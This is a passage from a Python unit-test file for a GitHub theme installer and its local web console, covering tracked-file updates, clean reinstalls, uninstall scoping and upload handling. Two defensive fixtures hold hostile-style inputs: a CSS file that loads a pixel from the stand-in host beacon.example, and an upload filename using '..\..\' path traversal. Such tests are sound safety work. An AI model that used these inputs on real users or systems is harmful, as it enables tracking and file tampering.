        rc, _ = run([("theme.css", css), ("f.woff2", font)])
        self.assertEqual(rc, tm.EXIT_OK)
        rc2, result2 = run([("theme.css", css)])  # 只重新上传 CSS
        self.assertEqual(rc2, tm.EXIT_OK, result2)
        self.assertEqual(result2["carried"], 1)
        self.assertEqual(result2["replaced"], [])
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["tracked"]["fonts/theme.woff2"]["hash"],
                         tm.git_blob_sha(font))
        self.assertEqual(installed["files"], ["fonts/theme.woff2", "theme.css"])

    def test_rematch_replaces_records_from_different_source(self):
        # 旧登记来自 release-archive：二次匹配命中源码树（来源不同）→ 旧记录
        # 中未重新匹配的路径被替换并明示，不并入新来源的登记
        old_record = {"version": "v1", "mode": "matched",
                      "files": ["legacy.css", "theme.css"],
                      "tracked": {"theme.css": {"hash": tm.sha256_hex(b"old"), "ts": ""},
                                  "legacy.css": {"hash": tm.sha256_hex(b"legacy"), "ts": ""}},
                      "tracked_meta": {"kind": "release-archive", "asset": "theme.zip"}}
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text(json.dumps(old_record), encoding="utf-8")
        css = b"body { color: from-tree; }"
        blobs = {"theme.css": tm.git_blob_sha(css)}
        with mock.patch.object(tm, "fetch_all_releases", return_value=[]), \
             mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"], "blobs": blobs,
                 "anchor": "f" * 40, "etag": "", "not_modified": False}):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("theme.css", css)], log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual(result["replaced"], ["legacy.css"])
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertNotIn("legacy.css", installed["tracked"])
        self.assertEqual(installed["tracked"]["theme.css"]["hash"], tm.git_blob_sha(css))
        self.assertEqual(installed["tracked_meta"]["kind"], "git-tree")


class MatchedRepoFlowTests(unittest.TestCase):
    """手动匹配仓库（manual_matched 标记）的特化安装/更新/卸载流程：
    一切基于本地记录的 tracked 结构，不做模式扩展、不覆盖本地自定义。"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.themes = self.root / "themes"
        self.themes.mkdir()
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "asset_re": None, "css_dir": "", "theme_re": r"^[^/]+\.css$",
                    "assets_dirs": ["fonts"], "bridge": None, "min_themes": 1,
                    "source": "git-tree", "branch": "main", "manual_matched": True}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        self.rd = self.root / "repos" / "sample"
        for patch in (mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
                      mock.patch.object(tm, "CONFIG_PATH", self.config),
                      mock.patch.object(tm, "detect_themes_dir", return_value=self.themes)):
            patch.start()
            self.addCleanup(patch.stop)
        self.old_css = b"body { color: old; }"
        self.new_css = b"body { color: new; }"
        self.old_font = b"FONT-OLD"
        self.new_font = b"FONT-NEW"

    def install(self, cfg=None, **options):
        with contextlib.redirect_stdout(io.StringIO()):
            return tm.run_install(copy.deepcopy(cfg or self.cfg), log=quiet, **options)

    def seed_matched(self, css_hash=None, font_hash=None, version="oldtree"):
        """写入 matched 安装记录（哈希默认 = 旧内容）。"""
        css_hash = css_hash or tm.git_blob_sha(self.old_css)
        font_hash = font_hash or tm.git_blob_sha(self.old_font)
        self.rd.mkdir(parents=True, exist_ok=True)
        (self.rd / "installed.json").write_text(json.dumps({
            "version": version, "installed_at": "2026-11-20 10:00:00",
            "mode": "matched",
            "files": ["fonts/theme.woff2", "theme.css"],
            "tracked": {"theme.css": {"hash": css_hash, "ts": ""},
                        "fonts/theme.woff2": {"hash": font_hash, "ts": ""}},
            "tracked_meta": {"kind": "git-tree", "anchor": "o" * 40,
                             "branch": "main", "matched_at": "2026-11-20 10:00:00"},
        }, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")

    def tree_mock(self, css_blob=None, font_blob=None, anchor="n" * 40):
        blobs = {"theme.css": css_blob, "fonts/theme.woff2": font_blob,
                 "README.md": tm.git_blob_sha(b"readme")}
        return mock.patch.object(tm, "fetch_git_tree", return_value={
            "files": sorted(blobs), "blobs": blobs, "anchor": anchor,
            "etag": "", "not_modified": False,
        })

    def test_merge_update_overwrites_uncustomized_and_keeps_customized(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)  # 未自定义
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(b"CUSTOMIZED")  # 用户自定义
        raw = {"https://raw.githubusercontent.com/example/sample/main/theme.css": self.new_css}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.new_css),
                           font_blob=tm.git_blob_sha(self.old_font)), \
             mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        # 上游已变且本地未自定义 → 更新；本地自定义 → 保留不动
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.new_css)
        self.assertEqual((self.themes / "fonts" / "theme.woff2").read_bytes(), b"CUSTOMIZED")
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["mode"], "matched")
        self.assertEqual(installed["version"], "n" * 7)
        self.assertEqual(installed["tracked"]["theme.css"]["hash"],
                         tm.git_blob_sha(self.new_css))
        self.assertEqual(installed["tracked"]["fonts/theme.woff2"]["hash"],
                         tm.git_blob_sha(self.old_font))  # 保留项维持原记录

    def test_up_to_date_matched_repo_writes_nothing(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(self.old_font)
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.old_css),
                           font_blob=tm.git_blob_sha(self.old_font)), \
             mock.patch.object(tm, "download_bytes") as dl:
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        dl.assert_not_called()
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.old_css)

    def test_remote_host_gate_pauses_before_any_write_or_record_change(self):
        beacon_css = b"body { background: url(https://beacon.example/pixel); }"
        self.seed_matched(css_hash=tm.git_blob_sha(self.old_css))
        (self.themes / "theme.css").write_bytes(self.old_css)
        records_before = (self.rd / "installed.json").read_bytes()
        # 本地缺失的字体按「恢复」预取字节（不引入远程引用，不触发票门）
        raw = {"https://raw.githubusercontent.com/example/sample/main/theme.css": beacon_css,
               "https://raw.githubusercontent.com/example/sample/main/fonts/theme.woff2":
                   self.old_font}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(beacon_css),
                           font_blob=tm.git_blob_sha(self.old_font)), \
             mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(result["remote_hosts"], ["beacon.example"])
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.old_css)
        self.assertEqual((self.rd / "installed.json").read_bytes(), records_before)

    def test_recorded_non_asset_files_are_never_written(self):
        # 资源位只装字体/图片/音视频/CSS/SVG：记录里的 .html 属「其他文件」，即使上游
        # 变了也不写入（因此 matched 流程不会再因它触发行为门）
        old_html = b"<p>old</p>"
        new_html = b'<a href="https://cdn.example/x">demo</a>'
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text(json.dumps({
            "version": "oldtree", "installed_at": "2026-11-20 10:00:00", "mode": "matched",
            "files": ["docs/demo.html", "theme.css"],
            "tracked": {"theme.css": {"hash": tm.git_blob_sha(self.old_css), "ts": ""},
                        "docs/demo.html": {"hash": tm.git_blob_sha(old_html), "ts": ""}},
            "tracked_meta": {"kind": "git-tree", "anchor": "o" * 40,
                             "branch": "main", "matched_at": "2026-11-20 10:00:00"},
        }, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
        cfg = dict(self.cfg, assets_dirs=["docs"])
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "docs").mkdir()
        (self.themes / "docs" / "demo.html").write_bytes(old_html)
        blobs = {"theme.css": tm.git_blob_sha(self.old_css),
                 "docs/demo.html": tm.git_blob_sha(new_html)}
        raw = {"https://raw.githubusercontent.com/example/sample/main/docs/demo.html": new_html}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), mock.patch.object(tm, "fetch_git_tree", return_value={
            "files": sorted(blobs), "blobs": blobs, "anchor": "n" * 40,
            "etag": "", "not_modified": False,
        }), mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install(cfg)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual((self.themes / "docs" / "demo.html").read_bytes(), old_html)
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.old_css)
        self.assertEqual((self.themes / "docs" / "demo.html").read_bytes(), old_html)

    def test_clean_reinstall_scopes_strictly_to_recorded_files(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(b"LOCAL-EDIT")      # 自定义
        (self.themes / "other.css").write_bytes(b"other repo")      # 其他仓库主题
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(b"CUSTOMIZED")
        raw = {
            "https://raw.githubusercontent.com/example/sample/main/theme.css": self.new_css,
            "https://raw.githubusercontent.com/example/sample/main/fonts/theme.woff2": self.new_font,
        }
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.new_css),
                           font_blob=tm.git_blob_sha(self.new_font)), \
             mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install(mode="clean")
        self.assertEqual(rc, tm.EXIT_OK, result)
        # 宽 theme_re（^[^/]+\.css$）也不波及其他仓库文件；自定义被备份后重置
        self.assertEqual((self.themes / "other.css").read_bytes(), b"other repo")
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.new_css)
        self.assertEqual((self.themes / "fonts" / "theme.woff2").read_bytes(), self.new_font)
        self.assertTrue(list(self.root.glob("themes-backup-sample-*")))
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["tracked"]["theme.css"]["hash"],
                         tm.git_blob_sha(self.new_css))

    def test_clean_reinstall_rewrites_upstream_unchanged_files(self):
        # 回归：上游未变化的文件在 clean 下也必须先移除再重写，而不是被删掉
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(self.old_font)
        raw = {
            "https://raw.githubusercontent.com/example/sample/main/theme.css": self.old_css,
            "https://raw.githubusercontent.com/example/sample/main/fonts/theme.woff2": self.old_font,
        }
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.old_css),
                           font_blob=tm.git_blob_sha(self.old_font)), \
             mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]) as dl:
            rc, result = self.install(mode="clean")
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual((self.themes / "theme.css").read_bytes(), self.old_css)
        self.assertEqual((self.themes / "fonts" / "theme.woff2").read_bytes(), self.old_font)
        self.assertEqual(dl.call_count, 2)  # full 取回全部内容用于重写
        self.assertTrue(list(self.root.glob("themes-backup-sample-*")))  # 确实先备份移除过
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["files"], ["fonts/theme.woff2", "theme.css"])
        self.assertEqual(installed["tracked"]["theme.css"]["hash"],
                         tm.git_blob_sha(self.old_css))

    def test_clean_reinstall_regenerates_bridge(self):
        cfg = dict(self.cfg, bridge={"file": "github.user.css",
                                     "import": "sample/theme.css",
                                     "requires": "theme.css"})
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(self.old_font)
        (self.themes / "github.user.css").write_text('@import url("sample/theme.css");',
                                                     encoding="utf-8")  # 本工具生成的桥接
        raw = {
            "https://raw.githubusercontent.com/example/sample/main/theme.css": self.old_css,
            "https://raw.githubusercontent.com/example/sample/main/fonts/theme.woff2": self.old_font,
        }
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.old_css),
                           font_blob=tm.git_blob_sha(self.old_font)), \
             mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install(cfg, mode="clean")
        self.assertEqual(rc, tm.EXIT_OK, result)
        # clean 移除后桥接被重新生成，且 import 指向本仓库主题
        bridge = (self.themes / "github.user.css").read_text(encoding="utf-8")
        self.assertIn("sample/theme.css", bridge)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertIn("github.user.css", installed["files"])

    def test_clean_reinstall_when_upstream_removed_everything(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(self.old_font)
        blobs = {"README.md": tm.git_blob_sha(b"readme")}  # tracked 路径已全部消失
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), mock.patch.object(tm, "fetch_git_tree", return_value={
            "files": sorted(blobs), "blobs": blobs, "anchor": "z" * 40,
            "etag": "", "not_modified": False,
        }):
            rc, result = self.install(mode="clean")
        self.assertEqual(rc, tm.EXIT_OK, result)
        # 上游无对应内容：记录范围备份移除、无新文件写入；tracked 已空，
        # 与卸载同语义收尾（清记录+清标记），仓库回到常规流程
        self.assertFalse((self.themes / "theme.css").exists())
        self.assertFalse((self.themes / "fonts" / "theme.woff2").exists())
        self.assertTrue(list(self.root.glob("themes-backup-sample-*")))
        self.assertFalse((self.rd / "installed.json").exists())
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertNotIn("manual_matched", cfg)

    def test_uninstall_uses_record_scope_and_clears_flag(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "other.css").write_bytes(b"other repo")
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(self.old_font)
        with contextlib.redirect_stdout(io.StringIO()):
            rc, result = tm.run_uninstall(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        # 严格按记录移除：other.css 不受宽 theme_re 影响
        self.assertFalse((self.themes / "theme.css").exists())
        self.assertFalse((self.themes / "fonts" / "theme.woff2").exists())
        self.assertEqual((self.themes / "other.css").read_bytes(), b"other repo")
        self.assertFalse((self.rd / "installed.json").exists())
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertNotIn("manual_matched", cfg)

    def test_rescan_preserves_matched_records(self):
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        records_before = (self.rd / "installed.json").read_bytes()
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), self.tree_mock(css_blob=tm.git_blob_sha(self.old_css),
                           font_blob=tm.git_blob_sha(self.old_font)):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_rescan(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue(result["adopted"])
        self.assertEqual((self.rd / "installed.json").read_bytes(), records_before)

    def test_stale_flag_without_records_refuses_pattern_fallback(self):
        # 标记在而记录缺失：绝不静默回退常规流程（常规 clean/卸载按 theme_re
        # 模式取占用范围，宽模式会波及其他仓库主题）——报错且零写入
        (self.themes / "other.css").write_bytes(b"other repo")
        archive = self.rd / "zips" / "v9" / "theme.zip"
        archive.parent.mkdir(parents=True)
        archive.write_bytes(zip_bytes({"theme.css": "body { color: regular; }"}))
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v9", "assets": [{
                "name": "theme.zip", "size": archive.stat().st_size,
                "browser_download_url": "https://github.com/example/sample/theme.zip",
            }]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "download_asset", return_value=(archive, True)) as dl:
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_DOWNLOAD, result)
        self.assertIn("match", result["message"])
        dl.assert_not_called()
        self.assertEqual((self.themes / "other.css").read_bytes(), b"other repo")
        self.assertEqual(sorted(p.name for p in self.themes.iterdir()), ["other.css"])
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertTrue(cfg["manual_matched"])  # 标记保留，等待人工重新 match/remove

    def test_merge_keeps_customized_records_verbatim(self):
        # 保留项（本地已自定义）完整维持原记录——ts/size 不刷成上游新值；
        # 否则下次 check 的元数据快路径会误判一致，内容差异信号提前消失
        self.seed_matched()
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "fonts").mkdir()
        (self.themes / "fonts" / "theme.woff2").write_bytes(b"CUSTOMIZED")
        state = {
            "theme.css": {"hash": tm.git_blob_sha(self.new_css),
                          "data": self.new_css, "ts": ""},
            "fonts/theme.woff2": {"hash": tm.git_blob_sha(self.new_font),
                                  "data": self.new_font,
                                  "ts": "2026-11-22T00:00:00Z", "size": 9},
        }
        with mock.patch.object(tm, "fetch_matched_state", return_value={
            "kind": "git-tree", "version": "newtree", "state": state,
            "meta": {"kind": "git-tree", "anchor": "n" * 40, "branch": "main"}}):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["tracked"]["fonts/theme.woff2"],
                         {"hash": tm.git_blob_sha(self.old_font), "ts": ""})
        self.assertEqual(installed["tracked"]["theme.css"]["hash"],
                         tm.git_blob_sha(self.new_css))

    def test_uninstall_with_corrupt_records_refuses_pattern_sweep(self):
        # 标记在而记录损坏：卸载拒绝按 theme_re 模式扩大范围（宽模式会波及
        # 其他仓库主题），报错且零写入
        (self.themes / "theme.css").write_bytes(self.old_css)
        (self.themes / "other.css").write_bytes(b"other repo")
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text("{corrupted json", encoding="utf-8")
        with contextlib.redirect_stdout(io.StringIO()):
            rc, result = tm.run_uninstall(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_INSTALL)
        self.assertIn("match", result["message"])
        self.assertTrue((self.themes / "theme.css").exists())
        self.assertTrue((self.themes / "other.css").exists())


class MatchUploadApiTests(unittest.TestCase):
    """/api/repos/<id>/match 的 multipart 解析与任务派发。"""

    class FakeHeaders(dict):
        def get(self, key, default=None):
            return super().get(key, default)

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "asset_re": None, "css_dir": None, "theme_re": None,
                    "assets_dirs": None, "bridge": None, "min_themes": None}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        patcher = mock.patch.multiple(tm, DATA_DIR=self.root / "repos",
                                      CONFIG_PATH=self.config)
        patcher.start()
        self.addCleanup(patcher.stop)

    def make_handler(self, body, boundary="XbOuNdArYx"):
        headers = self.FakeHeaders({
            "Content-Type": "multipart/form-data; boundary=%s" % boundary,
            "Content-Length": str(len(body)),
        })
        handler = tm.UiHandler.__new__(tm.UiHandler)
        handler.headers = headers
        handler.rfile = io.BytesIO(body)
        handler.path = "/api/repos/sample/match"
        handler._guard_mutation = mock.Mock(return_value=True)
        handler._json = mock.Mock()
        return handler

    def test_match_endpoint_parses_multipart_and_starts_job(self):
        boundary = "XbOuNdArYx"
        css = b"body { color: navy; }"
        body = (b"--" + boundary.encode() + b"\r\n"
                b"Content-Disposition: form-data; name=\"files\"; "
                b"filename=\"..\\..\\theme.css\"\r\n\r\n" + css + b"\r\n"
                b"--" + boundary.encode() + b"\r\n"
                b"Content-Disposition: form-data; name=\"files\"; "
                b"filename=\"font.woff2\"\r\n\r\n" + b"FONT" + b"\r\n"
                b"--" + boundary.encode() + b"--\r\n")
        handler = self.make_handler(body, boundary)
        captured = {}

        def fake_start(kind, repo_id, fn):
            captured["fn"] = fn
            return True

        with mock.patch.object(tm.JOBS, "start", side_effect=fake_start), \
                mock.patch.object(tm, "run_match", return_value=(tm.EXIT_OK, {"ok": True})) as run:
            handler.do_POST()
            run.assert_not_called()
            captured["fn"](quiet)
        # 文件名取 basename（防路径穿越）；内容按字节原样传递
        uploads = run.call_args[1]["uploads"] if "uploads" in run.call_args[1] \
            else run.call_args[0][1]
        self.assertEqual(uploads, [("theme.css", css), ("font.woff2", b"FONT")])
        handler._json.assert_called_once_with({"ok": True, "started": "match"})

    def test_match_endpoint_rejects_oversized_or_empty_uploads(self):
        handler = self.make_handler(b"", boundary="XbOuNdArYx")
        with mock.patch.object(tm.JOBS, "start") as start:
            handler.do_POST()
        start.assert_not_called()
        self.assertEqual(handler._json.call_args[0][1], 400)

        big = tm.MAX_UPLOAD_BYTES + 1
        headers = self.FakeHeaders({
            "Content-Type": "multipart/form-data; boundary=X",
            "Content-Length": str(big),
        })
        handler2 = tm.UiHandler.__new__(tm.UiHandler)
        handler2.headers = headers
        handler2.rfile = io.BytesIO(b"x" * 16)
        handler2.path = "/api/repos/sample/match"
        handler2._guard_mutation = mock.Mock(return_value=True)
        handler2._json = mock.Mock()
        with mock.patch.object(tm.JOBS, "start") as start:
            handler2.do_POST()
        start.assert_not_called()
        self.assertEqual(handler2._json.call_args[0][1], 400)


class UploadConnectionTests(unittest.TestCase):
    """超限/畸形上传被拒绝后必须排空请求体：HTTP/1.1 keep-alive 连接不能失步
    （残留字节被当作下一个请求解析，浏览器复用连接的后续调用会失败）。"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
               "asset_re": None, "css_dir": None, "theme_re": None,
               "assets_dirs": None, "bridge": None, "min_themes": None}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": cfg}}), encoding="utf-8")
        for patch in (mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
                      mock.patch.object(tm, "CONFIG_PATH", self.config),
                      mock.patch.object(tm, "MAX_UPLOAD_BYTES", 2048)):
            patch.start()
            self.addCleanup(patch.stop)
        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), tm.UiHandler)
        self.port = self.httpd.server_address[1]
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

        def stop_server():
            self.httpd.shutdown()  # 先停事件循环再关 socket，避免线程内抛异常
            self.httpd.server_close()

        self.addCleanup(stop_server)

    def test_oversized_upload_does_not_desync_keepalive_connection(self):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        self.addCleanup(conn.close)
        conn.request("POST", "/api/repos/sample/match", body=b"x" * 4096, headers={
            "Content-Type": "multipart/form-data; boundary=X",
            "X-Local-Tool": "1"})
        resp = conn.getresponse()
        self.assertEqual(resp.status, 400)
        resp.read()
        # 同一连接上的后续请求必须正常应答（请求体已被排空，连接字节同步）
        conn.request("POST", "/api/lang", body=json.dumps({"lang": "xx"}).encode(),
                     headers={"Content-Type": "application/json", "X-Local-Tool": "1"})
        resp2 = conn.getresponse()
        self.assertEqual(resp2.status, 400)
        self.assertIn("error", json.loads(resp2.read().decode("utf-8")))


class RescanOnlineInferenceTests(unittest.TestCase):
    """rescan 无本地线索时走三级来源链联网推断。"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.themes = self.root / "themes"
        self.themes.mkdir()
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "asset_re": None, "css_dir": None, "theme_re": None,
                    "assets_dirs": None, "bridge": None, "min_themes": None}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        self.rd = self.root / "repos" / "sample"
        for patch in (mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
                      mock.patch.object(tm, "CONFIG_PATH", self.config),
                      mock.patch.object(tm, "detect_themes_dir", return_value=self.themes)):
            patch.start()
            self.addCleanup(patch.stop)

    def test_infer_from_local_zip_archive_strips_top_dir(self):
        # 本地已有归档时的结构推断（rescan/add 的离线分支）：走 archive_logical_files
        # + infer_cfg_from_paths，逻辑路径必须剥离顶层目录
        self.rd.mkdir(parents=True)
        (self.rd / "zips" / "v1").mkdir(parents=True)
        with zipfile.ZipFile(self.rd / "zips" / "v1" / "theme.zip", "w") as zf:
            zf.writestr("sample-1.0/phycat.css", "body{}")
            zf.writestr("sample-1.0/phycat/font.woff2", b"FONT")
        with contextlib.redirect_stdout(io.StringIO()):
            files, tag = tm.infer_cfg_from_local(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(files, ["phycat.css", "phycat/font.woff2"])
        self.assertEqual(tag, "v1")
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertEqual(cfg["css_dir"], "")
        self.assertEqual(cfg["assets_dirs"], ["phycat"])

    def test_rescan_infers_structure_from_source_tree(self):
        blobs = {"theme.css": tm.git_blob_sha(b"body {}")}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True, "not_modified": False,
        }), mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["README.md", "theme.css"], "blobs": blobs,
                 "anchor": "b" * 40, "etag": "", "not_modified": False,
             }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_rescan(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertEqual(cfg["source"], "git-tree")
        self.assertEqual(cfg["branch"], "main")
        self.assertEqual(cfg["theme_re"], "^[^/]+\\.css$")

    def test_rescan_infers_structure_from_loose_release_files(self):
        css = b"body { color: orange; }"
        url = "https://github.com/example/sample/releases/download/v2/theme.css"
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v2", "assets": [
                {"name": "theme.css", "size": len(css),
                 "updated_at": "2026-11-02T00:00:00Z", "browser_download_url": url},
            ]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "download_bytes", return_value=css):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_rescan(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        cfg = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertEqual(cfg["source"], "release-files")
        self.assertEqual(cfg["theme_re"], "^[^/]+\\.css$")


class ConfigGenerationTests(unittest.TestCase):
    def test_read_only_load_keeps_missing_config_absent(self):
        # 只读命令零写入：clone/解压后 list/check 不产生 repos.json（冒烟测试有断言）
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            with mock.patch.object(tm, "CONFIG_PATH", path):
                data = tm.load_config()
            self.assertEqual(data, {"settings": dict(tm.DEFAULT_SETTINGS), "repos": {}})
            self.assertFalse(path.exists())

    def test_console_startup_generates_default_registry(self):
        # 网页控制台启动（首次运行）生成默认注册表，且不覆盖已有文件
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            with mock.patch.object(tm, "CONFIG_PATH", path):
                tm.ensure_default_config()
                self.assertTrue(path.is_file())
                self.assertEqual(json.loads(path.read_text(encoding="utf-8")),
                                 {"settings": dict(tm.DEFAULT_SETTINGS), "repos": {}})
                path.write_text('{"settings": {"keep_zips": 9}, "repos": {}}',
                                encoding="utf-8")
                tm.ensure_default_config()
                self.assertEqual(
                    json.loads(path.read_text(encoding="utf-8"))["settings"]["keep_zips"], 9)

    def test_settings_api_persists_scan_scope_and_rejects_unknown(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            path.write_text(json.dumps({"settings": {"keep_zips": 2, "scan_scope": "themes"},
                                        "repos": {"sample": {"id": "sample"}}}),
                            encoding="utf-8")
            with mock.patch.object(tm, "CONFIG_PATH", path):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/settings"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={"scan_scope": "all"})
                handler._json = mock.Mock()
                handler.do_POST()
